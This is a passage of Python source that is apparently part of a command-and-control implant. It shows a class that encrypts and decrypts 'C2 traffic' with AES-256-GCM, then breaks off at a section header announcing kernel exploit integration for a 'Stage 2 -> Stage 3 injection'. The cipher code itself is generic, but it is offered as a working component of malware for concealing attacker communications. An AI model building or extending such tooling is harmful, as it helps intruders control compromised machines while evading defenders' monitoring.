class CryptoHandler:
    """AES-256-GCM encryption/decryption for C2 traffic."""

    def __init__(self, key: bytes):
        assert len(key) == 32, "Key must be 32 bytes"
        self.key = key

    def encrypt(self, data: bytes) -> bytes:
        iv = os.urandom(12)
        cipher = Cipher(algorithms.AES(self.key), modes.GCM(iv),
                       backend=default_backend())
        encryptor = cipher.encryptor()
        ciphertext = encryptor.update(data) + encryptor.finalize()
        return iv + ciphertext + encryptor.tag

    def decrypt(self, data: bytes) -> bytes:
        iv = data[:12]
        tag = data[-16:]
        ciphertext = data[12:-16]
        cipher = Cipher(algorithms.AES(self.key), modes.GCM(iv, tag),
                       backend=default_backend())
        decryptor = cipher.decryptor()
        return decryptor.update(ciphertext) + decryptor.finalize()


# =============================================================================
# KERNEL EXPLOIT INTEGRATION (Stage 2 -> Stage 3 injection)
# =============================================================================
